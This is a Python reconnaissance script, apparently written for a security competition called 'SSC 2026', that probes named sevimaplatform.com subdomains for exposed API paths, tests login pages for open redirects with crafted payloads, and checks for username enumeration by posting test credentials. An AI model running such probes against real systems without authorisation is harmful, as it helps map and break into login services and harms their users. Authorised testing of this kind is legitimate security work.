"""
SSC 2026 - Deep Probe: API Discovery & Open Redirect Test
Probe endpoint API, login form, open redirect, dan info disclosure
"""
import requests
import json
import sys
from urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

SESSION = requests.Session()
SESSION.verify = False
SESSION.timeout = 10

# ─── Temuan dari recon sebelumnya ────────────────────────────────────────────
# CBT redirect ke /directlogin
# univ-a/b redirect ke /gate/login
# SSO dan API pakai nginx
# CBT dan univ-a/b pakai Apache

# ─── Open Redirect Test ──────────────────────────────────────────────────────

REDIRECT_PARAMS = [
    "redirect", "next", "return", "return_url", "redirect_url",
    "url", "to", "goto", "destination", "redir", "r",
    "callback", "continue", "target", "location", "forward"
]

REDIRECT_PAYLOADS = [
    "https://google.com",
    "//google.com",
    "https://google.com%2F@sso.ssc.sevimaplatform.com",
    "/\\google.com",
]

LOGIN_ENDPOINTS = [
    ("sso",    "https://sso.ssc.sevimaplatform.com/login"),
    ("sso",    "https://sso.ssc.sevimaplatform.com/auth/login"),
    ("cbt",    "https://cbt.ssc.sevimaplatform.com/directlogin"),
    ("univ-a", "https://universitas-a.ssc.sevimaplatform.com/gate/login"),
    ("univ-b", "https://universitas-b.ssc.sevimaplatform.com/gate/login"),
]

API_PROBE_PATHS = [
    "/api",
    "/api/v1",
    "/api/v2",
    "/api/v1/users",
    "/api/v1/students",
    "/api/v1/courses",
    "/api/v1/auth",
    "/api/v1/login",
    "/api/v1/profile",
    "/api/v1/me",
    "/api/me",
    "/api/user",
    "/api/status",
    "/api/health",
    "/health",
    "/status",
    "/version",
    "/info",
    "/.well-known/security.txt",
    "/robots.txt",
    "/sitemap.xml",
    "/swagger",
    "/swagger-ui",
    "/swagger.json",
    "/openapi.json",
    "/docs",
    "/graphql",
    "/api/graphql",
]


def test_open_redirect(base_url, name):
    print(f"\n  [OPEN REDIRECT] Testing {name}: {base_url}")
    found = []
    for param in REDIRECT_PARAMS:
        for payload in REDIRECT_PAYLOADS[:2]:  # test 2 payload utama
            test_url = f"{base_url}?{param}={payload}"
            try:
                r = SESSION.get(test_url, allow_redirects=False, timeout=8)
                loc = r.headers.get("Location", "")
                if loc and ("google.com" in loc or loc.startswith("//") or "evil" in loc):
                    msg = f"    [FOUND!] param={param} payload={payload} -> Location: {loc}"
                    print(msg)
                    found.append({"param": param, "payload": payload, "location": loc, "url": test_url})
            except Exception:
                pass
    if not found:
        print(f"    Tidak ditemukan open redirect")
    return found


def probe_api_endpoints(base_url, name):
    print(f"\n  [API PROBE] {name}: {base_url}")
    interesting = []
    for path in API_PROBE_PATHS:
        url = base_url.rstrip("/") + path
        try:
            r = SESSION.get(url, allow_redirects=False, timeout=8)
            ct = r.headers.get("Content-Type", "")
            if r.status_code in (200, 201):
                msg = f"    [200] {path}"
                if "json" in ct:
                    msg += " [JSON RESPONSE!]"
                    try:
                        data = r.json()
                        snippet = str(data)[:120]
                        msg += f"\n         Data: {snippet}"
                    except Exception:
                        pass
                print(msg)
                interesting.append({
                    "path": path,
                    "status": r.status_code,
                    "content_type": ct,
                    "size": len(r.content),
                })
            elif r.status_code in (301, 302, 307, 308):
                loc = r.headers.get("Location", "")
                print(f"    [{r.status_code}] {path} -> {loc}")
            elif r.status_code == 403:
                print(f"    [403] {path} (exists but forbidden - interesting!)")
                interesting.append({"path": path, "status": 403, "content_type": ct})
            # 401, 404, 500 skip (not interesting enough)
        except Exception:
            pass
    return interesting


def check_username_enumeration(login_url, name):
    """Test apakah login mengembalikan pesan berbeda untuk email valid vs invalid."""
    print(f"\n  [USERNAME ENUM] {name}: {login_url}")

    test_cases = [
        ("admin@sevima.com", "wrongpassword123!"),
        ("nonexistent_xyz_99999@invalid.test", "wrongpassword123!"),
        ("test@test.com", "wrongpassword123!"),
    ]

    results = []
    for email, pw in test_cases:
        # Test form POST
        try:
            r = SESSION.post(login_url, data={"email": email, "password": pw},
                           timeout=8, allow_redirects=False)
            results.append({
                "email": email,
                "status": r.status_code,
                "size": len(r.content),
                "location": r.headers.get("Location", ""),
            })
        except Exception:
            # Try JSON
            try:
                r = SESSION.post(login_url,
                               json={"email": email, "password": pw},
                               headers={"Content-Type": "application/json"},
                               timeout=8, allow_redirects=False)
                results.append({
                    "email": email,
                    "status": r.status_code,
                    "size": len(r.content),
                })
            except Exception:
                pass

    if len(results) >= 2:
        sizes = [r["size"] for r in results]
        statuses = [r["status"] for r in results]
        print(f"    Results:")
        for r2 in results:
            print(f"      {r2['email'][:30]:30s} -> status={r2['status']} size={r2['size']}")
        if len(set(sizes)) > 1:
            print(f"    [!] Response SIZE berbeda -> kemungkinan USERNAME ENUMERATION!")
        elif len(set(statuses)) > 1:
            print(f"    [!] Status code berbeda -> kemungkinan USERNAME ENUMERATION!")
        else:
            print(f"    Tidak ada perbedaan yang jelas")
    return results


def main():
    print("\n" + "="*65)
    print("  SSC 2026 - Deep Probe: API + Redirect + Enum")
    print("="*65)

    all_findings = {}

    # 1. API probe setiap target
    print("\n" + "─"*65)
    print("  FASE 1: API ENDPOINT DISCOVERY")
    print("─"*65)

    api_targets = [
        ("sso",    "https://sso.ssc.sevimaplatform.com"),
        ("api",    "https://api-edlink.ssc.sevimaplatform.com"),
        ("edlink", "https://edlink.ssc.sevimaplatform.com"),
        ("cbt",    "https://cbt.ssc.sevimaplatform.com"),
        ("univ-a", "https://universitas-a.ssc.sevimaplatform.com"),
        ("univ-b", "https://universitas-b.ssc.sevimaplatform.com"),
    ]

    for name, url in api_targets:
        endpoints = probe_api_endpoints(url, name)
        all_findings[f"{name}_endpoints"] = endpoints

    # 2. Open redirect test pada login pages
    print("\n" + "─"*65)
    print("  FASE 2: OPEN REDIRECT TEST")
    print("─"*65)

    for name, url in LOGIN_ENDPOINTS:
        redirects = test_open_redirect(url, name)
        if redirects:
            all_findings[f"{name}_redirect"] = redirects

    # 3. Username enumeration
    print("\n" + "─"*65)
    print("  FASE 3: USERNAME ENUMERATION TEST")
    print("─"*65)

    for name, url in LOGIN_ENDPOINTS[:3]:  # cek 3 login page utama
        check_username_enumeration(url, name)

    # 4. Save findings
    print("\n" + "─"*65)
    print("  FINDINGS SUMMARY")
    print("─"*65)

    total_interesting = sum(len(v) for v in all_findings.values() if isinstance(v, list))
    print(f"\n  Total interesting endpoints/findings: {total_interesting}")

    with open("reports/ssc2026_deep_probe.json", "w") as f:
        json.dump(all_findings, f, indent=2)
    print(f"  Report saved: reports/ssc2026_deep_probe.json")


if __name__ == "__main__":
    main()
